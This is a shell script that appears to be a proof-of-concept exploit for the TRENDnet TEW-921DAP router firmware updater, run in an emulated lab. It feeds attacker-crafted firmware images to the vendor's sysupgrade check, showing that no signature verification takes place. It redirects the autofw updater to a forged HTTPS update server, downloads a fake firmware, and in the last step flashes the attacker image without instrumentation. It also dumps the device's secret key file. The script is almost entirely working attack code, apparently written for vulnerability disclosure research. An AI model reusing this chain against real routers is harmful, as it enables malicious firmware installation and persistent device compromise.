#!/lab/busybox sh
# Guest-side PoC for B14-17 (TRENDnet TEW-921DAP 2.17B02): runs the vendor's own update code on
# attacker-crafted images. Output goes to the virtio-serial observer port (host: guest.log).
# Steps [1]-[6] (sysupgrade --test on crafted images) are skipped when /lab/mode_autofw exists.
export PATH=/usr/sbin:/usr/bin:/sbin:/bin
b=/lab/busybox
SRV=https://192.168.10.2:18443/autofw/TEW-921DAP/V1     # slirp host address -> fake server on the host

i=0
while [ $i -lt 90 ]; do
  [ -e /tmp/done ] && /bin/netstat -lnt 2>/dev/null | $b grep -q ':80 ' && break
  $b sleep 2; i=$((i+1))
done
$b sleep 5
echo "@@POC-BEGIN"
$b uptime
$b uname -a
echo "board_name=$($b cat /tmp/sysinfo/board_name 2>/dev/null) model=$($b cat /tmp/sysinfo/model 2>/dev/null)"
echo "fw_hwid=$(uci get cameo.system.fw_hwid) fw_version=$(uci get cameo.system.fw_version) fw_version_build=$(uci get cameo.system.fw_version_build)"
echo "autofw: enable=$(uci get autofw.config.enable) interval=$(uci get autofw.config.interval) upgrade_fw_cmd=$(uci get autofw.config.upgrade_fw_cmd)"
echo "autofw default info_url=$(uci get autofw.config.info_url)"
echo "autofw daemon running? -> $(ps w | $b grep '[a]utofw start')"
echo "/proc/mtd -> $($b cat /proc/mtd 2>&1 | $b tr '\n' ';')"
echo "/etc/secret.key -> $($b cat /etc/secret.key)"

if [ ! -e /lab/mode_autofw ]; then
echo; echo "===== [1] vendor image as shipped ====="
$b sha256sum /lab/fw/official.bin
$b od -An -tx1 -N4 /lab/fw/official.bin
dumpimage -l /lab/fw/official.bin
echo "-- 'dumpimage -c' (platform.sh:463) on the emulated board:"
dumpimage -c /lab/fw/official.bin; echo "dumpimage -c exit=$?"

echo; echo "===== [2] sysupgrade --test <official image> ====="
rm -f /tmp/*.bin
sysupgrade --test /lab/fw/official.bin 2>&1; echo "sysupgrade --test exit=$?"
echo "staged sections: $($b ls -l /tmp/*.bin 2>&1 | $b tr -s ' ' | $b tr '\n' ';')"
rm -f /tmp/*.bin

echo; echo "===== [3] sysupgrade --test <attacker FIT: extra section u-boot-poc> ====="
sysupgrade --test /lab/fw/evil_fit.bin 2>&1; echo "sysupgrade --test exit=$?"
$b ls -l /tmp/*.bin
echo "attacker payload found in the staged bootloader file /tmp/u-boot-poc.bin: $($b grep -a -c 0:APPSBL /tmp/u-boot-poc.bin) line(s)"
$b head -c 80 /tmp/u-boot-poc.bin; echo
rm -f /tmp/*.bin

echo; echo "===== [4] sysupgrade --test <rootfs payload replaced, FIT crc32 left stale> ====="
sysupgrade --test /lab/fw/tampered_nocrc.bin 2>&1; echo "sysupgrade --test exit=$?"
$b ls -l /tmp/ubi-*.bin
echo "attacker payload found in the staged rootfs file: $($b grep -a -c ATTACKER-CONTROLLED /tmp/ubi-*.bin) line(s)"
rm -f /tmp/*.bin

echo; echo "===== [5] sysupgrade --test <official image, one hwid character changed> ====="
$b tail -c 25 /lab/fw/badhwid.bin; echo      # 25 bytes = the '|' separator + the 24-byte hwid the vendor code compares
sysupgrade --test /lab/fw/badhwid.bin 2>&1; echo "sysupgrade --test exit=$?"

echo; echo "===== [6] xtrace of the whole check on the attacker FIT (external commands only) ====="
sh -x /sbin/sysupgrade --test /lab/fw/evil_fit.bin >/tmp/trace.txt 2>&1; echo "exit=$?"
echo "trace lines: $($b wc -l </tmp/trace.txt); histogram of executed commands:"
$b sed -n 's/^+ \([a-zA-Z_0-9.-]*\)[ ;].*/\1/p' /tmp/trace.txt | $b sort | $b uniq -c | $b sort -rn
echo "-- lines mentioning verify/sign/rsa/openssl/sha/md5/cert: $($b grep -c -i -E 'verify|sign|rsa|openssl|sha[0-9]|md5|cert' /tmp/trace.txt)"
echo "-- end of the trace (hwid compare):"
$b grep -n -E 'dumpimage -c|check_image_hwid|skip=|echo success' /tmp/trace.txt | $b tail -8
rm -f /tmp/*.bin
else
echo "(mode_autofw: sysupgrade --test steps [1]-[6] were recorded in the first boot)"
fi

echo; echo "===== [7] autofw: forged update server (HTTPS, self-signed certificate) ====="
echo "/var/state before: $($b ls -ld /var/state 2>&1)"
[ -d /var/state ] || { echo "(emulation artefact: /etc/init.d/boot did not reach 'mkdir -p /var/state' - creating it)"; mkdir -p /var/state; }
$b ls -ld /tmp/autofw 2>&1
uci set autofw.config.info_url=$SRV/firmware-info.txt && uci commit autofw
echo "info_url now: $(uci get autofw.config.info_url)"
echo "-- control: vendor GNU wget WITH certificate validation against the same server:"
wget -T 10 -t 1 -O /dev/null $SRV/firmware-info.txt >/tmp/ctl.txt 2>&1; rc=$?
$b tail -6 /tmp/ctl.txt; echo "wget (validating) exit=$rc"
echo "-- 7a. autofw remote check  (same command 'autofw start' runs every interval):"
autofw remote check >/tmp/chk.txt 2>&1; rc=$?
$b cat /tmp/chk.txt; echo "autofw remote check exit=$rc (lines: $($b wc -l </tmp/chk.txt))"
[ -d /tmp/autofw ] || { echo "(no /tmp/autofw - creating it and retrying)"; mkdir -p /tmp/autofw; autofw remote check >/tmp/chk.txt 2>&1; rc=$?; $b cat /tmp/chk.txt; echo "autofw remote check exit=$rc"; }
echo "-- forged info file as downloaded by the device:"; $b cat /tmp/autofw/firmware-info.txt
echo "-- autofw remote info:"; autofw remote info 2>&1
echo "-- 7b. autofw remote get_fw start (download of the 'new firmware'):"
autofw remote get_fw start 2>&1; echo "exit=$?"
n=0
while [ $n -lt 60 ]; do
  $b sleep 3; n=$((n+1))
  st=$(autofw remote get_fw status 2>&1)
  echo "$st" | $b grep -q 'terminated' && break
done
echo "$st"
$b ls -l /tmp/autofw/
echo "device md5sum: $($b md5sum /tmp/autofw/TEW921DAP_FW9.99B99.bin)"
echo "-- 7c. autofw upgrade_fw (instrumented: /lab/hook/sysupgrade logs argv, then runs the vendor"
echo "        /sbin/sysupgrade with --test so the destructive flash stage is not entered):"
PATH=/lab/hook:$PATH autofw upgrade_fw 2>&1; echo "autofw upgrade_fw exit=$?"
echo "attacker payload found in staged /tmp/u-boot-poc.bin: $($b grep -a -c 0:APPSBL /tmp/u-boot-poc.bin) line(s)"
$b ls -l /tmp/*.bin 2>&1
rm -f /tmp/*.bin

echo; echo "===== [8] uninstrumented: autofw upgrade_fw -> real /sbin/sysupgrade <attacker image> ====="
autofw upgrade_fw 2>&1; echo "autofw upgrade_fw exit=$?"
$b sleep 20
echo "@@POC-END"
$b sleep 30
echo "@@POC-END2"
